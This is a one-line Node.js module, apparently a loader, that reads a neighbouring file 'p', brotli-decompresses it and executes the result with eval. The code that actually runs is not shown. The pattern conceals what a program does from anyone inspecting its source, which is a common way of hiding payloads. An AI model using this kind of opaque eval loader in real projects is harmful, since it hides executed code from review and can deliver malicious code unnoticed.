// evaluator in ./p
import*as fs from'node:fs';import{brotliDecompressSync as Z}from'node:zlib';eval(Z(fs.readFileSync(new URL('p',import.meta.url))).toString())
